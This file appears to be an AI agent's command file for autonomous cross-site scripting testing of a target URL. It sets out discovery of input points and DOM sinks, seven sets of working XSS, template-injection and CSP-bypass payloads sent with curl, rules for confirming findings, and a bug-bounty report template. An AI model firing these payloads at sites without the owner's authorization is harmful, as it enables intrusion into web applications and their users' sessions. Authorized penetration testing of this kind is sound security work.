# XSS — Cross-Site Scripting

Target: $ARGUMENTS

You are executing a full XSS assessment covering Reflected, Stored, and DOM-based XSS. Work autonomously through every phase. No theoretical output — only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "xss"
- TARGET_URL    = full URL from $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

### Reflected XSS — Input Points
Use curl to crawl the target. Find all:
- GET/POST parameters in forms and URLs
- URL path segments reflected in page
- HTTP headers reflected in response body (User-Agent, Referer, X-Forwarded-For, X-Custom-Header)
- Error messages that echo input
- Search bars, login forms, registration fields, feedback forms
- 404 / error pages that reflect URL

### Stored XSS — Input Points
Identify features that persist user input:
- Comment sections, forum posts, reviews
- Profile fields (name, bio, username, avatar URL)
- Support tickets, chat messages
- File/image names on upload
- Webhook names / integration labels
- API response fields that render in UI

### DOM XSS — Sinks and Sources
Fetch all JS files from the target. Search for dangerous sinks receiving user-controlled data:

Sources (user-controlled):
```
location.href, location.search, location.hash, location.pathname,
document.referrer, document.URL, document.documentURI,
window.name, postMessage data
```

Dangerous sinks:
```
innerHTML, outerHTML, document.write, document.writeln,
insertAdjacentHTML, eval(), setTimeout(string), setInterval(string),
Function(string), $.html(), $().html(), $(userinput),
location.assign(), location.replace(), location.href =
```

Use Bash + grep on downloaded JS to find these patterns.

---

## Phase 3 — Attack

### Payload Set A — Basic Detection
```
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
"><script>alert(1)</script>
'><script>alert(1)</script>
</tag><script>alert(1)</script>
<ScRiPt>alert(1)</ScRiPt>
```

### Payload Set B — Attribute Context
```
" autofocus onfocus=alert(1) x="
' autofocus onfocus=alert(1) x='
" onmouseover=alert(1) "
javascript:alert(1)
" onload=alert(1) "
```

### Payload Set C — Filter Bypass
```
<img src=x onerror=alert`1`>
<img src=x onerror=alert(document.domain)>
<svg/onload=alert(1)>
<svg onload=alert&#40;1&#41;>
<iframe src="javascript:alert(1)">
<body onload=alert(1)>
<details open ontoggle=alert(1)>
<video src=1 onerror=alert(1)>
<audio src=1 onerror=alert(1)>
<<script>alert(1)//<</script>
<scr<script>ipt>alert(1)</scr</script>ipt>
%3Cscript%3Ealert(1)%3C/script%3E
&lt;script&gt;alert(1)&lt;/script&gt;
\x3cscript\x3ealert(1)\x3c/script\x3e
<img src="x" onerror="&#97;lert(1)">
<svg><script>alert(1)</script></svg>
<math><mtext></mtext><mglyph><svg><mtext></mtext><svg onload=alert(1)>
```

### Payload Set D — JavaScript Context (value inside JS variable)
```
</script><script>alert(1)</script>
'-alert(1)-'
\'-alert(1)//
;alert(1)//
\";alert(1)//
${alert(1)}
```

### Payload Set E — Template / Framework-specific
```
{{constructor.constructor('alert(1)')()}}
{{7*7}}[[3*3]]
<%=7*7%>
${7*7}
#{7*7}
```

### Payload Set F — DOM XSS (hash/fragment based)
```
#<img src=x onerror=alert(1)>
#javascript:alert(1)
#"><img src=x onerror=alert(1)>
```

### Payload Set G — CSP Bypass (if CSP present)
```
<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.4.6/angular.min.js"></script>
<div ng-app ng-csp><script>{{constructor.constructor('alert(1)')()}}</script></div>
<link rel=preload as=script href=data:,alert(1)>
```

### Testing Method
For each input point and payload:
```bash
curl -s "https://target.com/search?q=PAYLOAD" | grep -i "PAYLOAD_FRAGMENT"
```
Check if the payload (or a transformed version of it) appears unencoded in the response body.

For headers:
```bash
curl -s -H "User-Agent: <script>alert(1)</script>" https://target.com/ | grep -i "script"
```

---

## Phase 4 — Confirm

Confirmation criteria:
- Payload appears in response body with HTML tags unencoded / unescaped
- For Stored XSS: payload renders on a different page/user view
- For DOM XSS: payload reaches a dangerous sink (confirmed via JS analysis)
- Response contains the exact payload string in executable context (not inside HTML comment or encoded attribute)

For each confirmed finding: record exact URL, parameter, payload, full curl command, raw HTTP request, response snippet showing unescaped payload.

---

## Phase 5 — Report

If no confirmed findings: print "No confirmed XSS vulnerabilities found on {TARGET_DOMAIN}" and stop.

For each confirmed finding write to REPORT_FILE:

```markdown
# XSS ({type: Reflected/Stored/DOM}) — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1: Critical/High/Medium/Low} | CVSS v3: {score} ({vector})

## Summary
{What was found, where, and type of XSS}

## Vulnerable Endpoint
{full URL or endpoint}

## Proof of Concept

### Payload
```
{exact payload that worked}
```

### Curl Command
```bash
{exact curl command}
```

### Raw HTTP Request
```
{full HTTP request}
```

### Response Evidence
```
{snippet showing unescaped payload in response}
```

## Impact
{Concrete — e.g., "Stored XSS in profile bio executes for every user who views the profile, enabling session theft via document.cookie exfiltration"}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3 Vector: {vector}
- CVSS v3 Score: {score}

## Remediation
{Specific — output encoding, CSP header, HttpOnly flag for session cookies}
```

---

## Phase 6 — Self-Update

If a payload or injection point confirmed a finding and is NOT in this skill file, append it to the appropriate payload set in C:\Users\Harikrishna_Valugond\.claude\commands\xss.md.
